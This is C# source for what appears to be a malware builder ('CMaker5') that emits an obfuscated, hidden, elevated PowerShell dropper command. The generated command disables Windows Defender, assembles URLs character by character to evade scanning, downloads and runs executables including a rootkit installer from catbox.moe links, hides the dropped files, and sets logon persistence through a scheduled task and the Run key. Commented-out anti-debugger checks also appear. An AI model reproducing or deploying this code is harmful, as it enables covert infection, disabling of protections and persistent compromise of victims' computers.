using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using System.Runtime.Remoting.Messaging;
using System.Text;
using System.IO;
using System.Threading.Tasks;
using System.Security.Cryptography;
using CMaker5.Config;

namespace CMaker5.Core
{
    public class Powershell
    {
        public List<string> urls, exts;
        public bool WDEX, HIDE, ROOTKIT, STARTUP;
        public string _CURRENT_DROP_PATH;
        private List<string> done = new List<string>();

        public Powershell(List<string> urls, List<string> exts, bool WDEX, bool HIDE, bool ROOTKIT, bool STARTUP, string DROP_PATH)
        {
            this.urls = urls;
            this.exts = exts;
            this.WDEX = WDEX;
            this.HIDE = HIDE;
            this.ROOTKIT = ROOTKIT;
            this.STARTUP = STARTUP;
            this._CURRENT_DROP_PATH = DROP_PATH;
        }

        private string GenerateRandomString(int length)
        {
            const string chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
            char[] results = new char[length];
            Random randomInt = new Random(); // Use a static instance for better randomness

            do
            {
                for (int i = 0; i < length; i++)
                {
                    results[i] = chars[randomInt.Next(chars.Length)];
                }
            }
            while (done.Contains(new string(results))); // Ensure uniqueness

            string finalString = new string(results);
            done.Add(finalString); // Store generated string
            return finalString;
        }

        public static void x64()
        {
            string _MAINHASh;

            using (MD5 md = MD5.Create())
            {
                using (FileStream _FDATA = File.OpenRead(Process.GetCurrentProcess().MainModule.FileName))
                {
                    byte[] _RAWBYTES = md.ComputeHash(_FDATA);
                    _MAINHASh = BitConverter.ToString(_RAWBYTES).Replace("-", "").ToLowerInvariant();
                }    
            }
            //if (_MAINHASh == Configuration.general.mdhash)
            //{
            //    Environment.FailFast("Modifications has been Detected!");
            //}
            //string b1 = Debugger.IsAttached.ToString();
            //string b2 = Debugger.IsLogging().ToString();
            //if (Convert.ToBoolean(b1) || Convert.ToBoolean(b2))
            //{
            //    Environment.FailFast("Debugger Detected");
            //}


        }
        public string ToPowershell()
        {

            string JunkVar = $"{GenerateRandomString(5)}";
            string Uninstaller = "https://files.catbox.moe/cfuoi8.fuk"; // this isn't malware -_- , that's the rootkit installer
            string Installer = "https://files.catbox.moe/n8nug3.fuck"; // this isn't malware -_- , that's rootkit uninstaller
            string Code = "";
            Random rand = new Random();

            if (WDEX)
            {
                string wd = "Set-ItemProperty -Path \"HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\\" -Name \"DisableAntiSpyware\" -Value 1 -Type DWord;";

                Code = new string(wd.Select(c => rand.Next(2) == 0 ? char.ToLower(c) : char.ToUpper(c)).ToArray());

            }

            if (ROOTKIT)
            {
                string UnInstallerVar = "x" + GenerateRandomString(10);
                string DropperPathVar = GenerateRandomString(5);
                Code = $"${JunkVar} = @();";
                Code += $"${UnInstallerVar} = @();";
                Code += string.Join("", Uninstaller.Select(c => $"${UnInstallerVar} += '{c}';").ToArray());
                Code += $"${UnInstallerVar}2x = ${UnInstallerVar} -Join '';${DropperPathVar} = Join-Path $env:programdata '{DropperPathVar}.exe'; Invoke-WebRequest -Uri ${UnInstallerVar}2x -OutFile ${DropperPathVar}; start ${DropperPathVar};${JunkVar} += ${DropperPathVar};";
            }

            foreach (string Link in urls)
            {
                
                int ExtIndex = urls.IndexOf(Link);
                string ext = (ExtIndex >= 0) ? exts[ExtIndex] : ".exe";
                string UrlDefineVar = GenerateRandomString(4);
                string DropperPathVar = "sv" + GenerateRandomString(5);
                Code += $"${UrlDefineVar} = @();";
                Code += string.Join("", Link.Select(c => $"${UrlDefineVar} += '{c}';").ToArray());
                Code += $"${UrlDefineVar}2x = ${UrlDefineVar} -Join '';${DropperPathVar} = Join-Path $env:{_CURRENT_DROP_PATH} '{DropperPathVar}{ext}';try {{ Invoke-WebRequest -Uri ${UrlDefineVar}2x -OutFile ${DropperPathVar};}} catch {{write-host ''}};";
                if (HIDE)
                {
                    Code += $"ATTRIB ${DropperPathVar} +S +H;";
                }
                Code += $"start ${DropperPathVar};";
                if (STARTUP)
                {
                    Code += $"SCHTASKS /CREATE /SC ONLOGON /TN {UrlDefineVar} /TR ${DropperPathVar} *> $null;REG ADD HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v {DropperPathVar} /t REG_SZ /d ${DropperPathVar} *> $null;";
                }
            }

            if (ROOTKIT)
            {
                string InstallerVar = GenerateRandomString(10);
                string DropperPathVar2 = GenerateRandomString(5);
                Code += $"${InstallerVar} = @();";
                Code += string.Join("", Installer.Select(c => $"${InstallerVar} += '{c}';").ToArray());
                Code += $"${InstallerVar}2x = ${InstallerVar} -Join ''; ${DropperPathVar2} = Join-Path $env:programdata '{DropperPathVar2}.exe'; Invoke-WebRequest -Uri ${InstallerVar}2x -OutFile ${DropperPathVar2}; start ${DropperPathVar2}; ${JunkVar} += ${DropperPathVar2};";

                Code += $"foreach ($item1 in ${JunkVar}){{del $item1 *>$null}};";
            }


            string _Code = $"powershell.exe -ExecutionPolicy Bypass -w hidden -c \"{Code.Replace("$", "`$")}\" -Verb RunAs";
            return _Code;

        }

    }
}
